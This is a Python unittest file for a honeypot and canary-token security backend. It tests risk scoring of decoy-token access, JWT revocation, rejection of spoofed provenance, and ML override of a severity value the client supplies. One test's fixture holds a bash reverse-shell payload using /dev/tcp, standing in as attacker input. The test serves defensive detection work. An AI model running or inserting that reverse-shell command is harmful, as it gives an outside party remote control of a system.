import unittest
import sys
from pathlib import Path
from fastapi import HTTPException

backend_dir = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(backend_dir))

from app.database import init_db
from app.services.auth import (
    init_auth_db,
    create_access_token,
    decode_access_token,
    revoke_token,
    is_token_revoked
)
from app.services.canary_service import canary_service, assess_canary_risk
from app.services.honeypot_collector import honeypot_collector

class TestSecurityPhase5(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        init_db()
        init_auth_db()
        canary_service.init_default_tokens()

    def test_01_evidence_based_canary_risk_scoring(self):
        # 1. High-value decoy credential
        cred_token = {"id": "CANARY-AWS-TEST", "token_type": "aws_key", "name": "Decoy AWS Root", "is_active": 1}
        risk, threat, conf, reason = assess_canary_risk(cred_token, "198.51.100.5", "Boto3/1.26", {})
        self.assertGreaterEqual(risk, 90)
        self.assertEqual(threat, "CRITICAL")
        self.assertGreaterEqual(conf, 0.95)
        self.assertIn("credential", reason.lower())

        # 2. Web beacon accessed by search engine crawler
        beacon_token = {"id": "CANARY-BEACON-TEST", "token_type": "web_beacon", "name": "Salary Doc", "is_active": 1}
        risk_bot, threat_bot, conf_bot, reason_bot = assess_canary_risk(beacon_token, "66.249.66.1", "Mozilla/5.0 (compatible; Googlebot/2.1)", {})
        self.assertLessEqual(risk_bot, 50)
        self.assertEqual(threat_bot, "MEDIUM")
        self.assertIn("crawler", reason_bot.lower())

        # 3. Web beacon accessed by command-line hacker tool (curl)
        risk_cli, threat_cli, conf_cli, reason_cli = assess_canary_risk(beacon_token, "203.0.113.88", "curl/7.88.1", {})
        self.assertGreaterEqual(risk_cli, 80)
        self.assertIn("script or cli tool", reason_cli.lower())

        # 4. Web beacon accessed by interactive desktop browser
        risk_ui, threat_ui, conf_ui, reason_ui = assess_canary_risk(beacon_token, "198.51.100.12", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0", {})
        self.assertEqual(risk_ui, 75)
        self.assertEqual(threat_ui, "HIGH")

    def test_02_jwt_token_revocation(self):
        token = create_access_token({"sub": "analyst", "role": "analyst"})
        payload = decode_access_token(token)
        jti = payload.get("jti")
        self.assertIsNotNone(jti)
        self.assertFalse(is_token_revoked(jti))

        # Revoke token
        success = revoke_token(token, reason="Test analyst logout")
        self.assertTrue(success)
        self.assertTrue(is_token_revoked(jti))

        # Attempt to decode revoked token should raise HTTPException 401
        with self.assertRaises(HTTPException) as ctx:
            decode_access_token(token)
        self.assertEqual(ctx.exception.status_code, 401)
        self.assertIn("revoked", ctx.exception.detail.lower())

    def test_03_provenance_spoofing_protection(self):
        # External log attempting to claim physical host sensor origin
        spoofed_payload = {
            "source_ip": "198.51.100.77",
            "targeted_honeypot": "Untrusted External Feed",
            "service": "HTTP",
            "event_type": "External Probe",
            "raw_payload": "GET /test HTTP/1.1",
            "collection_tier": "LIVE_SENSOR"  # Spoofed!
        }
        res = honeypot_collector.ingest_single_event(spoofed_payload)
        self.assertTrue(res["persisted"])

        # Check DB to confirm collection_tier was downgraded to LIVE_HONEYPOT
        from app.database import get_db_connection
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT collection_tier FROM events WHERE id = ?", (res["event_id"],))
        tier = cursor.fetchone()[0]
        conn.close()
        self.assertEqual(tier, "LIVE_HONEYPOT", "External unverified ingestion must not be permitted to claim LIVE_SENSOR")

    def test_04_client_severity_tampering_overridden_by_ml(self):
        # Attacker payload claiming low severity
        malicious_payload = {
            "source_ip": "198.51.100.88",
            "targeted_honeypot": "Cowrie Decoy",
            "service": "SSH",
            "event_type": "Interactive Shell",
            "raw_payload": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "severity": "low",  # Client trying to downplay exploit severity
            "collection_tier": "LIVE_HONEYPOT"
        }
        res = honeypot_collector.ingest_single_event(malicious_payload)
        self.assertTrue(res["ml_threat"])
        self.assertIn(res["severity"], ["critical", "high"], "Server ML engine must override client-supplied severity")

if __name__ == "__main__":
    unittest.main()
